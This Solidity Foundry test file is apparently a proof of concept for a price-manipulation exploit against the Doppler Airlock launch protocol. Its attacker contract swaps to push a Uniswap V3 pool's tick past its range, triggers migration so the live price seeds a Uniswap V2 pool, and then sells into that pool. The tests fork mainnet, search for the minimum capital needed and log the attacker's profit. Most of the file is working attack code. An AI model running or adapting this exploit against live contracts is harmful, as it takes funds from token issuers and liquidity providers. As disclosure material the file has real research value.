// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.24;

import { Test } from "forge-std/Test.sol";

import { IUniswapV3Factory } from "@v3-core/interfaces/IUniswapV3Factory.sol";
import { IUniswapV3Pool } from "@v3-core/interfaces/IUniswapV3Pool.sol";
import { ISwapRouter } from "@v3-periphery/interfaces/ISwapRouter.sol";
import { TickMath } from "@v4-core/libraries/TickMath.sol";

import { Airlock, CreateParams, ModuleState } from "src/Airlock.sol";
import { TopUpDistributor } from "src/TopUpDistributor.sol";
import { GovernanceFactory } from "src/governance/GovernanceFactory.sol";
import {
    InitData as V3InitData,
    LockableUniswapV3Initializer,
    PoolStatus as V3PoolStatus
} from "src/initializers/LockableUniswapV3Initializer.sol";
import { IGovernanceFactory } from "src/interfaces/IGovernanceFactory.sol";
import { ILiquidityMigrator } from "src/interfaces/ILiquidityMigrator.sol";
import { IPoolInitializer } from "src/interfaces/IPoolInitializer.sol";
import { ITokenFactory } from "src/interfaces/ITokenFactory.sol";
import { IUniswapV2Factory } from "src/interfaces/IUniswapV2Factory.sol";
import { IUniswapV2Router02 } from "src/interfaces/IUniswapV2Router02.sol";
import { UniswapV2MigratorSplit } from "src/migrators/UniswapV2MigratorSplit.sol";
import { DopplerERC20V1Factory } from "src/tokens/DopplerERC20V1Factory.sol";
import { BeneficiaryData } from "src/types/BeneficiaryData.sol";

import { dopplerERC20V1FactoryData, predictDopplerERC20V1Address } from "test/shared/DopplerERC20V1FactoryHelper.sol";

import {
    UNISWAP_V2_FACTORY_MAINNET,
    UNISWAP_V2_ROUTER_MAINNET,
    UNISWAP_V3_FACTORY_MAINNET,
    UNISWAP_V3_ROUTER_MAINNET,
    WETH_MAINNET
} from "test/shared/Addresses.sol";

interface IERC20Minimal {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IWETH9 is IERC20Minimal {
    function deposit() external payable;
}

interface IUniswapV2PairMinimal {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

contract V3LiveSqrtPriceAttacker {
    Airlock public immutable airlock;
    address public immutable weth;
    address public immutable v3Router;
    address public immutable v2Router;

    constructor(Airlock _airlock, address _weth, address _v3Router, address _v2Router) {
        airlock = _airlock;
        weth = _weth;
        v3Router = _v3Router;
        v2Router = _v2Router;
    }

    receive() external payable { }

    function wrapETH() external payable {
        IWETH9(weth).deposit{ value: msg.value }();
    }

    function moveV3Tick(
        address asset,
        uint24 fee,
        bool isToken0,
        int24 farTick,
        int24 tickSpacing,
        uint256 amountIn
    ) public returns (uint256 amountOut) {
        IERC20Minimal(weth).approve(v3Router, type(uint256).max);

        int24 limitTick = isToken0 ? farTick + tickSpacing : farTick - tickSpacing;

        amountOut = ISwapRouter(v3Router)
            .exactInputSingle(
                ISwapRouter.ExactInputSingleParams({
                tokenIn: weth,
                tokenOut: asset,
                fee: fee,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: amountIn,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: TickMath.getSqrtPriceAtTick(limitTick)
            })
            );
    }

    function migrate(address asset) public {
        airlock.migrate(asset);
    }

    function sellAllAssetToV2(address asset) public returns (uint256 wethOut) {
        uint256 assetBalance = IERC20Minimal(asset).balanceOf(address(this));
        IERC20Minimal(asset).approve(v2Router, type(uint256).max);

        address[] memory path = new address[](2);
        path[0] = asset;
        path[1] = weth;

        uint256 wethBefore = IERC20Minimal(weth).balanceOf(address(this));

        IUniswapV2Router02(v2Router).swapExactTokensForTokens(assetBalance, 0, path, address(this), block.timestamp);

        uint256 wethAfter = IERC20Minimal(weth).balanceOf(address(this));
        wethOut = wethAfter - wethBefore;
    }

    function attackFullPath(
        address asset,
        uint24 fee,
        bool isToken0,
        int24 farTick,
        int24 tickSpacing,
        uint256 amountIn
    ) external returns (uint256 assetBought, uint256 wethOut) {
        assetBought = moveV3Tick(asset, fee, isToken0, farTick, tickSpacing, amountIn);
        migrate(asset);
        wethOut = sellAllAssetToV2(asset);
    }
}

contract V3LiveSqrtPriceMigrationProfitPoC is Test {
    Airlock internal airlock;
    DopplerERC20V1Factory internal tokenFactory;
    GovernanceFactory internal governanceFactory;
    LockableUniswapV3Initializer internal initializer;
    TopUpDistributor internal topUpDistributor;
    UniswapV2MigratorSplit internal v2Migrator;

    uint24 internal constant V3_FEE = 3000;
    int24 internal constant V3_TICK_SPACING = 60;

    struct Scenario {
        string name;
        uint256 initialSupply;
        uint256 numTokensToSell;
        int24 tickLower;
        int24 tickUpper;
        uint16 numPositions;
        uint256 maxShareToBeSold;
        uint256 maxCapital;
    }

    struct SetupData {
        address asset;
        address v3Pool;
        address v2Pool;
        int24 tickBefore;
        int24 farTick;
        bool isToken0;
    }

    function setUp() public {
        vm.createSelectFork(vm.envString("ETH_MAINNET_RPC_URL"), 21_093_509);

        airlock = new Airlock(address(this));
        tokenFactory = new DopplerERC20V1Factory(address(airlock));
        governanceFactory = new GovernanceFactory(address(airlock));

        initializer = new LockableUniswapV3Initializer(address(airlock), IUniswapV3Factory(UNISWAP_V3_FACTORY_MAINNET));

        topUpDistributor = new TopUpDistributor(address(airlock));

        v2Migrator = new UniswapV2MigratorSplit(
            address(airlock), IUniswapV2Factory(UNISWAP_V2_FACTORY_MAINNET), topUpDistributor, WETH_MAINNET
        );

        address[] memory modules = new address[](4);
        modules[0] = address(tokenFactory);
        modules[1] = address(governanceFactory);
        modules[2] = address(initializer);
        modules[3] = address(v2Migrator);

        ModuleState[] memory states = new ModuleState[](4);
        states[0] = ModuleState.TokenFactory;
        states[1] = ModuleState.GovernanceFactory;
        states[2] = ModuleState.PoolInitializer;
        states[3] = ModuleState.LiquidityMigrator;

        airlock.setModuleState(modules, states);
    }

    function test_realPath_closeRange_profitCheck() public {
        Scenario memory s = Scenario({
            name: "close range / thin v3 liquidity",
            initialSupply: 1_000_000 ether,
            numTokensToSell: 1_000_000 ether,
            tickLower: -600,
            tickUpper: 600,
            numPositions: 1,
            maxShareToBeSold: 0.23 ether,
            maxCapital: 10_000 ether
        });

        _runScenario(s, bytes32(uint256(777)));
    }

    function test_realPath_extraThin_profitCheck() public {
        Scenario memory s = Scenario({
            name: "extra thin / very close range",
            initialSupply: 100_000 ether,
            numTokensToSell: 100_000 ether,
            tickLower: -120,
            tickUpper: 120,
            numPositions: 1,
            maxShareToBeSold: 0.23 ether,
            maxCapital: 2000 ether
        });

        _runScenario(s, bytes32(uint256(888)));
    }

    function _runScenario(Scenario memory scenario, bytes32 salt) internal {
        emit log_string("========== SCENARIO ==========");
        emit log_string(scenario.name);

        SetupData memory d = _createRealPathPool(scenario, salt);

        emit log_named_address("asset", d.asset);
        emit log_named_address("v3Pool", d.v3Pool);
        emit log_named_address("v2Pool", d.v2Pool);
        emit log_named_int("tickBefore", d.tickBefore);
        emit log_named_int("farTick", d.farTick);
        emit log_named_string("assetIsToken0", d.isToken0 ? "true" : "false");

        V3LiveSqrtPriceAttacker attacker =
            new V3LiveSqrtPriceAttacker(airlock, WETH_MAINNET, UNISWAP_V3_ROUTER_MAINNET, UNISWAP_V2_ROUTER_MAINNET);

        vm.deal(address(attacker), scenario.maxCapital);
        attacker.wrapETH{ value: scenario.maxCapital }();

        (uint256 highBound, bool reachable) = _findWorkingHighOrZero(attacker, d, scenario.maxCapital);

        if (!reachable) {
            emit log_named_string("REACHABLE_WITH_MAX_CAPITAL", "NO");
            emit log_named_decimal_uint("maxCapital_WETH_18_decimals", scenario.maxCapital, 18);

            (, int24 tickAtMax,,,,,) = IUniswapV3Pool(d.v3Pool).slot0();

            // Actually move with maxCapital in a snapshot only to log the max reachable tick.
            uint256 snap = vm.snapshotState();
            attacker.moveV3Tick(d.asset, V3_FEE, d.isToken0, d.farTick, V3_TICK_SPACING, scenario.maxCapital);
            (, tickAtMax,,,,,) = IUniswapV3Pool(d.v3Pool).slot0();
            vm.revertToState(snap);

            emit log_named_int("tickReachableAtMaxCapital", tickAtMax);
            emit log_named_int("requiredFarTick", d.farTick);

            return;
        }

        emit log_named_string("REACHABLE_WITH_MAX_CAPITAL", "YES");

        uint256 minimumInputParam = _findMinimumAmount(attacker, d, highBound);

        emit log_named_uint("minimumInputParam_raw", minimumInputParam);
        emit log_named_decimal_uint("minimumInputParam_WETH_18_decimals", minimumInputParam, 18);

        vm.expectRevert();
        airlock.migrate(d.asset);

        uint256 wethStart = IERC20Minimal(WETH_MAINNET).balanceOf(address(attacker));
        uint256 assetStart = IERC20Minimal(d.asset).balanceOf(address(attacker));

        uint256 assetBought =
            attacker.moveV3Tick(d.asset, V3_FEE, d.isToken0, d.farTick, V3_TICK_SPACING, minimumInputParam);

        uint256 wethAfterMove = IERC20Minimal(WETH_MAINNET).balanceOf(address(attacker));
        uint256 assetAfterMove = IERC20Minimal(d.asset).balanceOf(address(attacker));

        (, int24 tickAfterMove,,,,,) = IUniswapV3Pool(d.v3Pool).slot0();

        emit log_named_int("tickAfterMove", tickAfterMove);
        emit log_named_uint("assetBoughtByManipulation_raw", assetBought);
        emit log_named_decimal_uint("assetBoughtByManipulation_18_decimals", assetBought, 18);

        uint256 actualWethSpent = wethStart - wethAfterMove;
        emit log_named_uint("actualWethSpent_raw", actualWethSpent);
        emit log_named_decimal_uint("actualWethSpent_18_decimals", actualWethSpent, 18);

        emit log_named_uint("assetAfterMove_raw", assetAfterMove);
        emit log_named_decimal_uint("assetAfterMove_18_decimals", assetAfterMove, 18);

        if (d.isToken0) {
            assertGe(tickAfterMove, d.farTick, "tick did not cross farTick");
        } else {
            assertLe(tickAfterMove, d.farTick, "tick did not cross farTick");
        }

        // Real Airlock.migrate().
        // This calls LockableUniswapV3Initializer.exitLiquidity(),
        // which returns LIVE slot0 sqrtPriceX96, then real UniswapV2MigratorSplit.migrate().
        airlock.migrate(d.asset);

        uint256 assetBeforeSell = IERC20Minimal(d.asset).balanceOf(address(attacker));
        emit log_named_uint("attackerAssetBeforeV2Sell_raw", assetBeforeSell);
        emit log_named_decimal_uint("attackerAssetBeforeV2Sell_18_decimals", assetBeforeSell, 18);

        assertGt(assetBeforeSell, assetStart, "attacker did not buy asset");

        _logV2Reserves(d.v2Pool);

        uint256 wethOutFromV2Sell = attacker.sellAllAssetToV2(d.asset);

        uint256 wethEnd = IERC20Minimal(WETH_MAINNET).balanceOf(address(attacker));
        uint256 assetEnd = IERC20Minimal(d.asset).balanceOf(address(attacker));

        emit log_named_uint("wethOutFromV2Sell_raw", wethOutFromV2Sell);
        emit log_named_decimal_uint("wethOutFromV2Sell_18_decimals", wethOutFromV2Sell, 18);

        emit log_named_uint("wethStart_raw", wethStart);
        emit log_named_decimal_uint("wethStart_WETH_18_decimals", wethStart, 18);

        emit log_named_uint("wethEnd_raw", wethEnd);
        emit log_named_decimal_uint("wethEnd_WETH_18_decimals", wethEnd, 18);

        emit log_named_uint("assetAfterSell_raw", assetEnd);

        int256 pnl = int256(wethEnd) - int256(wethStart);

        emit log_named_int("FINAL_PNL_RAW", pnl);

        if (pnl > 0) {
            emit log_named_string("PROFITABLE", "YES");
            emit log_named_decimal_uint("profit_WETH_18_decimals", uint256(pnl), 18);
        } else {
            emit log_named_string("PROFITABLE", "NO");
            emit log_named_decimal_uint("loss_WETH_18_decimals", uint256(-pnl), 18);
        }

        assertEq(assetEnd, 0, "attacker should have sold all acquired asset");
    }

    function _createRealPathPool(Scenario memory scenario, bytes32 salt) internal returns (SetupData memory d) {
        address predictedAsset = predictDopplerERC20V1Address(tokenFactory, salt);

        CreateParams memory params = CreateParams({
            initialSupply: scenario.initialSupply,
            numTokensToSell: scenario.numTokensToSell,
            numeraire: WETH_MAINNET,
            tokenFactory: ITokenFactory(tokenFactory),
            tokenFactoryData: dopplerERC20V1FactoryData(
                "V3 Profit PoC", "V3P", "TOKEN_URI", 0, 0, address(0), new address[](0)
            ),
            governanceFactory: IGovernanceFactory(governanceFactory),
            governanceFactoryData: abi.encode("V3 Profit PoC", 7200, 50_400, 0),
            poolInitializer: IPoolInitializer(initializer),
            poolInitializerData: abi.encode(
                V3InitData({
                    fee: V3_FEE,
                    tickLower: scenario.tickLower,
                    tickUpper: scenario.tickUpper,
                    numPositions: scenario.numPositions,
                    maxShareToBeSold: scenario.maxShareToBeSold,
                    beneficiaries: new BeneficiaryData[](0)
                })
            ),
            liquidityMigrator: ILiquidityMigrator(v2Migrator),
            liquidityMigratorData: abi.encode(address(0), uint256(0)),
            integrator: address(0),
            salt: salt
        });

        (address asset, address v3Pool,,,) = airlock.create(params);
        require(asset == predictedAsset, "asset mismatch");

        address v2Pool = IUniswapV2Factory(UNISWAP_V2_FACTORY_MAINNET).getPair(asset, WETH_MAINNET);
        require(v2Pool != address(0), "v2 pool not created");

        (, int24 tickBefore,,,,,) = IUniswapV3Pool(v3Pool).slot0();

        (address stateAsset, address stateNumeraire, int24 tickLower, int24 tickUpper,,, V3PoolStatus status) =
            initializer.getState(v3Pool);

        require(stateAsset == asset, "bad state asset");
        require(stateNumeraire == WETH_MAINNET, "bad state numeraire");
        require(status == V3PoolStatus.Initialized, "pool not initialized");

        bool isToken0 = asset == IUniswapV3Pool(v3Pool).token0();
        int24 farTick = isToken0 ? tickUpper : tickLower;

        d = SetupData({
            asset: asset, v3Pool: v3Pool, v2Pool: v2Pool, tickBefore: tickBefore, farTick: farTick, isToken0: isToken0
        });
    }

    function _findWorkingHigh(
        V3LiveSqrtPriceAttacker attacker,
        SetupData memory d,
        uint256 maxCapital
    ) internal returns (uint256 high) {
        high = 1 wei;

        for (uint256 i; i < 256; ++i) {
            if (_movesPastFarTick(attacker, d, high)) {
                return high;
            }

            high *= 2;
            require(high <= maxCapital, "maxCapital too low to reach farTick");
        }

        revert("no high bound found");
    }

    function _findMinimumAmount(
        V3LiveSqrtPriceAttacker attacker,
        SetupData memory d,
        uint256 highBound
    ) internal returns (uint256 minimumAmount) {
        uint256 low = 1;
        uint256 high = highBound;

        for (uint256 i; i < 160; ++i) {
            uint256 mid = (low + high) / 2;

            if (_movesPastFarTick(attacker, d, mid)) {
                high = mid;
            } else {
                low = mid + 1;
            }
        }

        return high;
    }

    function _movesPastFarTick(
        V3LiveSqrtPriceAttacker attacker,
        SetupData memory d,
        uint256 amountIn
    ) internal returns (bool) {
        uint256 snap = vm.snapshotState();

        try attacker.moveV3Tick(d.asset, V3_FEE, d.isToken0, d.farTick, V3_TICK_SPACING, amountIn) {
            (, int24 tickAfter,,,,,) = IUniswapV3Pool(d.v3Pool).slot0();

            vm.revertToState(snap);

            if (d.isToken0) {
                return tickAfter >= d.farTick;
            } else {
                return tickAfter <= d.farTick;
            }
        } catch {
            vm.revertToState(snap);
            return false;
        }
    }

    function _logV2Reserves(address v2Pool) internal {
        IUniswapV2PairMinimal pair = IUniswapV2PairMinimal(v2Pool);

        (uint112 reserve0, uint112 reserve1,) = pair.getReserves();

        emit log_named_address("v2Token0", pair.token0());
        emit log_named_address("v2Token1", pair.token1());
        emit log_named_uint("v2Reserve0_raw", uint256(reserve0));
        emit log_named_uint("v2Reserve1_raw", uint256(reserve1));
    }

    function _findWorkingHighOrZero(
        V3LiveSqrtPriceAttacker attacker,
        SetupData memory d,
        uint256 maxCapital
    ) internal returns (uint256 high, bool reachable) {
        high = 1 wei;

        for (uint256 i; i < 256; ++i) {
            if (_movesPastFarTick(attacker, d, high)) {
                return (high, true);
            }

            if (high > maxCapital / 2) {
                return (0, false);
            }

            high *= 2;
        }

        return (0, false);
    }

    function test_realPath_tinySale_profitCheck() public {
        Scenario memory s = Scenario({
            name: "tiny sale / very low liquidity / close range",
            initialSupply: 1000 ether,
            numTokensToSell: 1000 ether,
            tickLower: -60,
            tickUpper: 60,
            numPositions: 1,
            maxShareToBeSold: 0.23 ether,
            maxCapital: 50 ether
        });

        _runScenario(s, bytes32(uint256(999)));
    }
}
